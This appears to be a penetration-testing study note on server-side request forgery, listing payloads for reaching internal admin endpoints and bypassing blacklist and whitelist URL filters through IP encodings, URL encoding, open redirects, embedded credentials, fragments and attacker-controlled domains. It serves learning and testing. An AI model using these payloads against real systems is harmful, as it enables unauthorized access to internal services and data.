---
tags:
  - web
  - ssrf
  - pentest
---
# SSRF - Core Concepts & Filter Bypasses

**SSRF (Server-Side Request Forgery)** lets an attacker force a server-side application to send requests to unintended destinations—often internal backend services. Because the request originates from the company's own server, it can bypass firewalls and appear as trusted internal traffic, potentially exposing internal data or enabling remote code execution (RCE).

Example: replacing a stock-check URL parameter with an internal target:
```text
stockApi=http://localhost/admin
```

## Bypassing Blacklist-Based Filters
1. **Alternative IP encodings for `127.0.0.1`:**
   - **Decimal (DWORD):** `http://2130706433/admin`
   - **Octal:** `http://017700000001/admin`
   - **Shortened IPv4:** `http://127.1/admin`
   - **Hexadecimal:** `http://0x7F000001/admin`
   - **Mixed radix:** e.g., `0x7f.0.0.1` (some parsers reject this).
2. **Custom domain resolving to `127.0.0.1`:** Point your own domain (e.g., `evil.com`) to `127.0.0.1` so `127.0.0.1` never appears in the input string.
3. **URL encoding & case manipulation:**
   - Encode characters (e.g., `http://127%2e0%2e0%2e1/admin` or double-encode with `%252e`).
   - Change casing (e.g., `hTtP://127.0.0.1/AdMiN`).
   - Internationalized Domain Names (IDN) — rarely works.
4. **Open redirects:** Redirect from an allowed URL or your own server to the internal target:
   ```text
   http://attacker-server/redirect -> [http://127.0.0.1/admin](http://127.0.0.1/admin)
   ```
   Or chain an internal open redirect via a relative path parameter:
   ```text
   /product/nextProduct?currentProductId=1&path=[http://192.168.0.12:8080/admin](http://192.168.0.12:8080/admin)
   ```
   If still blocked, try double URL-encoding the target path (e.g., `http://127.0.0.1/%25%36%31%25%36%34%25%36%64%25%36%39%25%36%65` for `/admin`).

## Bypassing Whitelist-Based Filters
When only an allowed host (e.g., `stock.weliketoshop.net`) is accepted:
1. **Embedded credentials (`@`):**
   ```text
   http://allowed-host@127.0.0.1/admin
   ```
   The parser sees the allowed host as credentials and sends the request to `127.0.0.1`.
2. **URL fragment (`#`):**
   ```text
   [https://192.168.2.1](https://192.168.2.1)#allowed-host
   ```
   Everything after `#` is ignored as a fragment.
3. **Subdomains (DNS hierarchy):** Include the allowed domain as part of a hostname you control (e.g., `http://stock.weliketoshop.net.evil-host`).
4. **URL encoding (single or double):** Encode `@` (e.g., `%40`) or `#` when filters check raw characters.

## Related
- [[SSRF - Blind SSRF & OAST]]
- [[SSRF - Hidden Attack Surface]]